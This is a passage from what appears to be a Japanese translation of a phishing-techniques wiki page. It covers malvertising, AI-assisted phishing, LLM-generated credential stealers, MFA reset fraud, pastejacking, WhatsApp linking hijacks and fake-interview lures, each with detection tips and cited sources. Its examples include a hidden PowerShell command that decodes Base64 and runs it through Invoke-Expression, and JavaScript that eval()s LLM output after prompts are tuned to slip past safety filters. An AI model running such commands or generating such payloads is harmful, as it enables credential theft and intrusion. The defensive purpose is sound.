  powershell.exe -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('<b64_task>')) | Invoke-Expression"
  ```
  * これによりC2の柔軟性が保たれ（サーバーはDLLを更新せずにタスクを差し替えられます）、コンソールウィンドウも隠されます。`-WindowStyle Hidden`、`FromBase64String`、`Invoke-Expression`を併用する`rundll32.exe`の子プロセスとして起動したPowerShellを探してください。
* 防御側は、`...page.php?tynor=<COMPUTER>sss<USER>`の形式のHTTP(S)コールバックと、DLLの読み込み後に5分間隔で行われるポーリングを探すことができます。

---

## <span class="translation-source-anchor" id="display-triggered-malvertising-through-rtb"></span>RTBを介したディスプレイ広告起点のマルバタイジング

クリックが必要なスポンサー検索結果とは異なり、RTB広告では、広告クリエイティブがウェブサイトやアプリに表示される際に、サードパーティのJavaScriptが読み込まれることがあります。Citizen Labは、広告タグが広告識別子を使って別の判定サーバーを呼び出す事例を確認しました。ほとんどのインプレッションには空のレスポンスが返され、選ばれたインプレッションにはJavaScriptが返される可能性がありました。したがって、リプレイ時に無害なレスポンスが確認できても、すべての閲覧者が同じコンテンツを受け取ったとは限りません。<sup>[[14]](#references)</sup>

これは**配信メカニズム**であり、それ自体がエクスプロイトというわけではありません。広告配信のコンテキストでJavaScriptが実行されても、スパイウェアが自動的にインストールされるわけではありません。根本にあるブラウザーまたはOSのエクスプロイトは開示されていないため、広告インプレッションや意思決定サーバーへのリクエストだけでは、感染の証拠になりません。RTBターゲティングにおける識別子の紐付けについては、[脅威モデリングとアイデンティティの分離](../../privacy/threat-modeling-and-identity-separation.md)を参照してください。<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ai-enhanced-phishing-operations"></span>AIを活用したフィッシング攻撃
攻撃者は現在、**LLMと音声クローンAPI**を連携させ、完全にパーソナライズされた誘い文句とリアルタイムの対話を実現しています。

| レイヤー | 脅威アクターによる使用例 |
|-------|-----------------------------|
|自動化|文面をランダム化し、トラッキングリンクを含めたメール／SMSを10万件以上生成して送信する。|
|生成AI|公開情報のM&Aやソーシャルメディア上の内輪ネタに言及した*一度限り*のメールを作成する。折り返し電話を利用した詐欺では、CEOのディープフェイク音声を使う。|
|エージェント型AI|ドメインを自律的に登録し、公開情報を収集し、被害者がクリックしたものの認証情報を送信しなかった場合に、次の段階のメールを作成する。|

**防御:**  
• 信頼できない自動化ツールから送信されたメッセージを目立たせる**動的バナー**を追加する（ARC/DKIMの異常を利用）。  
• リスクの高い電話での依頼には**音声生体認証のチャレンジフレーズ**を導入する。  
• セキュリティ啓発プログラムで、AIが生成した誘い文句を継続的に模擬する。静的なテンプレートはもはや時代遅れです。

こちらも参照：認証情報を狙うエージェント型ブラウジングの悪用

{{#ref}}
ai-agent-mode-phishing-abusing-hosted-agent-browsers.md
{{#endref}}

こちらも参照：秘密情報の棚卸しと検出を目的とした、AIエージェントによるローカルCLIツールおよびMCPの悪用

{{#ref}}
ai-agent-abuse-local-ai-cli-tools-and-mcp.md
{{#endref}}

## <span class="translation-source-anchor" id="llm-assisted-runtime-assembly-of-phishing-javascript-in-browser-codegen"></span>LLMを利用したフィッシングJavaScriptの実行時生成（ブラウザー内コード生成）

攻撃者は無害に見えるHTMLを配信し、**実行時に情報窃取コードを生成**することができます。**信頼できるLLM API**にJavaScriptを要求して、ブラウザー内で実行します（例：`eval`または動的な`<script>`）。<sup>[[8]](#references)</sup>

1. **難読化としてのプロンプト:** プロンプト内に流出先URLやBase64文字列を埋め込み、安全フィルターを回避して幻覚を減らせるよう、表現を繰り返し調整する。
2. **クライアント側API呼び出し:** 読み込み時にJavaScriptが公開LLM（Gemini／DeepSeekなど）またはCDNプロキシを呼び出す。静的HTMLに含まれるのはプロンプト／API呼び出しのみ。
3. **組み立てて実行:** レスポンスを連結して実行する（訪問ごとにポリモーフィックに変化する）。

```javascript
fetch("https://llm.example/v1/chat",{method:"POST",body:JSON.stringify({messages:[{role:"user",content:promptText}]}),headers:{"Content-Type":"application/json",Authorization:`Bearer ${apiKey}`}})
  .then(r=>r.json())
  .then(j=>{const payload=j.choices?.[0]?.message?.content; eval(payload);});
```

4. **フィッシング／情報窃取:** 生成されたコードが誘導内容を個別化し（例: LogoKitのトークン解析）、認証情報をプロンプト内に隠されたエンドポイントへ送信する。

**回避の特徴**
- 通信は、よく知られたLLMドメインや信頼性の高いCDNプロキシに到達する。場合によっては、バックエンドへのWebSocket経由で行われる。
- 静的なペイロードはなく、悪意のあるJSはレンダリング後にのみ存在する。
- 非決定的な生成により、セッションごとに**固有**の情報窃取コードが生成される。

**検出のアイデア**
- JSを有効にしたサンドボックスを実行し、LLMの応答をソースとする**実行時の`eval`／動的スクリプト生成**を検知する。
- フロントエンドからLLM APIへのPOSTの直後に、返されたテキストに対して`eval`／`Function`が実行されていないか調査する。
- クライアント通信で未承認のLLMドメインが検出され、その後に認証情報のPOSTが続いた場合にアラートを出す。

---

## <span class="translation-source-anchor" id="mfa-fatigue--push-bombing-variant--forced-reset"></span>MFA疲労攻撃／プッシュ爆撃の亜種 – 強制リセット
従来型のプッシュ爆撃に加え、攻撃者はヘルプデスクとの通話中に**MFAの再登録を強制**し、ユーザーが現在使用しているトークンを無効化することがある。その後に表示されるログイン確認は、被害者には正規のものに見える。

```text
[Attacker]  →  Help-Desk:  “I lost my phone while travelling, can you unenrol it so I can add a new authenticator?”
[Help-Desk] →  AzureAD: ‘Delete existing methods’ → sends registration e-mail
[Attacker]  →  Completes new TOTP enrolment on their own device
```

AzureAD／AWS／Oktaのイベントを監視し、**`deleteMFA` + `addMFA`** が**同一IPから数分以内に**発生していないか確認する。



## <span class="translation-source-anchor" id="clipboard-hijacking--pastejacking"></span>クリップボード乗っ取り／ペーストジャッキング

攻撃者は、侵害されたWebページや類似ドメインのページから、悪意のあるコマンドを被害者のクリップボードへ気づかれないようコピーさせ、その後、ユーザーを誘導して**Win + R**、**Win + X**、またはターミナルウィンドウに貼り付けさせることで、ダウンロードや添付ファイルなしに任意のコードを実行できる。


{{#ref}}
clipboard-hijacking.md
{{#endref}}

## <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>モバイルフィッシングと悪意のあるアプリの配布（AndroidおよびiOS）


{{#ref}}
mobile-phishing-malicious-apps.md
{{#endref}}

### <span class="translation-source-anchor" id="whatsapp-device-linking-hijack-via-qr-social-engineering"></span>QRコードを使ったソーシャルエンジニアリングによるWhatsApp端末連携の乗っ取り
* 誘導ページ（例: 偽の省庁／CERT「チャンネル」）にWhatsApp Web／DesktopのQRコードを表示し、被害者にスキャンするよう指示することで、攻撃者の端末を気づかれないよう**連携端末**として追加する。<sup>[[12]](#references)</sup>
* 攻撃者は、セッションが解除されるまで、直ちにチャットや連絡先を閲覧できるようになる。被害者には後から「新しい端末が連携されました」という通知が表示される場合がある。防御側は、信頼できないQRコードページへのアクセス直後に発生した不審な端末連携イベントを調査できる。

### <span class="translation-source-anchor" id="mobilegated-phishing-to-evade-crawlerssandboxes"></span>クローラー／サンドボックス回避を目的としたモバイル限定フィッシング
攻撃者は、デスクトップのクローラーが最終ページに到達できないよう、単純なデバイスチェックでフィッシングの流れを制限するケースが増えている。よくある手口は、タッチ操作に対応したDOMかどうかを判定し、その結果をサーバーのエンドポイントへ送る短いスクリプトを使うことだ。モバイル以外のクライアントにはHTTP 500（または空白ページ）が返される一方、モバイルユーザーには一連のページがすべて表示される。<sup>[[7]](#references)</sup>

最小限のクライアント側スニペット（典型的なロジック）:

```html
<script src="/static/detect_device.js"></script>
```

`detect_device.js`のロジック（簡略版）:

```javascript
const isMobile = ('ontouchstart' in document.documentElement);
fetch('/detect', {method:'POST', headers:{'Content-Type':'application/json'}, body: JSON.stringify({is_mobile:isMobile})})
  .then(()=>location.reload());
```

よく見られるサーバーの挙動:
- 初回読み込み時にセッションCookieを設定します。
- `POST /detect {"is_mobile":true|false}`を受け付けます。
- `is_mobile=false`の場合、以降のGETリクエストには500（またはプレースホルダー）を返します。フィッシングコンテンツを配信するのは`true`の場合のみです。

ハンティングと検出のヒューリスティック：
- urlscanクエリ：`filename:"detect_device.js" AND page.status:500`
- Webテレメトリ：`GET /static/detect_device.js` → `POST /detect` → モバイル以外の場合はHTTP 500、正規のモバイル被害者の経路では後続のHTML/JSとともに200を返す、という一連の流れ。
- `ontouchstart`などのデバイスチェックだけを条件にコンテンツを表示するページはブロックするか、精査してください。

防御のヒント：
- モバイルに似せたフィンガープリントを設定し、JSを有効にしたクローラーを実行して、条件付きで表示されるコンテンツを明らかにします。
- 新規登録ドメインで`POST /detect`の後に不審な500応答があった場合は、アラートを発報します。

## <span class="translation-source-anchor" id="server-gated-camera-checks-in-fake-interviews"></span>偽の面接におけるサーバー側で制御されたカメラ確認

偽の面接ポータルでは、カメラの不具合を、ドライバーと称するものをインストールさせる口実にすることがあります。あるポータルでは、Startボタンはアカウントのサーバーから提供された`driverStatus`を確認してから、**初めて** `navigator.mediaDevices.getUserMedia()`を呼び出していました。ステータスがゼロの場合、カメラへのリクエストは省略され、6秒間「確認中」の状態が表示された後、互換性エラーが表示されました。実際のカメラへのリクエストは、ドライバーをインストール済みと判定されたアカウントに限って行われていました。ビデオは任意だったため、この失敗は技術的な前提条件ではなく、おびき寄せるためのものでした。<sup>[[15]](#references)</sup>

エラー画面から、「推奨VS Code設定」ページに誘導されました。そのページはブラウザーのユーザーエージェントに基づいてプラットフォーム固有のダウンロードを選び、候補者にローカルで実行するよう指示していました。ダウンロードされたインストーラーはNodeローダーを取得して実行しました。カメラのページを開いただけでは、ローダーは実行されませんでした。同じ採用フローでは、別途、持ち帰り課題も提示されていました。[ビルド時に実行されるTailwindプラグインのトリガー](../../pentesting-web/dependency-confusion.md#related-pattern-build-time-execution-through-a-project-plugin)。<sup>[[15]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [フィッシングに使われるドメインのバリエーションを生成する（Zeltser）](https://zeltser.com/domain-name-variations-in-phishing/)
- [2] [フィッシングを見つける：ツールと手法（0xPatrik）](https://0xpatrik.com/phishing-domains/)
- [3] [noVNCを使った認証情報の窃取と2FAの回避（mr.d0x）](https://mrd0x.com/bypass-2fa-using-novnc/)
- [4] [EvilnoVNCによるセッションの窃取と2FAの回避（darkbyte.net）](https://darkbyte.net/robando-sesiones-y-bypasseando-2fa-con-evilnovnc/)
- [5] [Debian WheezyでPostfixを使ってDKIMをインストールおよび設定する方法（DigitalOcean）](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy)
- [6] [2025年 Unit 42 グローバル・インシデント対応レポート ― ソーシャルエンジニアリング編](https://unit42.paloaltonetworks.com/2025-unit-42-global-incident-response-report-social-engineering-edition/)
- [7] [サイレント・スミッシング ― モバイル端末に限定したフィッシングインフラとヒューリスティック（Sekoia.io）](https://blog.sekoia.io/silent-smishing-the-hidden-abuse-of-cellular-router-apis/)
- [8] [ランタイムアセンブリ攻撃の新たな最前線：LLMを活用したリアルタイムでのフィッシングJavaScript生成](https://unit42.paloaltonetworks.com/real-time-malicious-javascript-through-llms/)
- [9] [なりすまし、クリックの乗っ取り、TDS：マルウェア配布エコシステムの内側](https://research.checkpoint.com/2026/impersonation-click-hijacking-and-tds-inside-a-malware-distribution-ecosystem/)
- [10] [Windows.comのビットスクワッティング（Remy Hax）](https://remyhax.xyz/posts/bitsquatting-windows/)
- [11] [ビット反転によるMicrosoftのwindows.comへのトラフィック乗っ取り（BleepingComputer）](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/)
- [12] [恋？ それとも……：パキスタンを標的としたスパイウェアキャンペーンでおとりに使われた偽の出会い系アプリ](https://www.welivesecurity.com/en/eset-research/love-actually-fake-dating-app-used-lure-targeted-spyware-campaign-pakistan/)
- [13] [ESET GhostChatのIoCとサンプル](https://github.com/eset/malware-ioc/tree/master/ghostchat)
- [14] [AdFectionの実態を暴く：Discover-Techはいかにしてターゲティング広告をゼロクリック型傭兵スパイウェアの配信経路へと変えたのか](https://citizenlab.ca/research/how-discover-tech-turned-targeted-ads-into-a-pipeline-for-spyware/)
- [15] [JFrog セキュリティリサーチ - Contagious Interview - 感染まであと一度の面接](https://research.jfrog.com/post/accurasofthire-fake-interview)
- [16] [Check Point Research - 光るものすべてが金とは限らない](https://research.checkpoint.com/2026/not-all-that-glitters-is-gold-tracking-copperdragons-sparrow-framework-around-the-globe/)
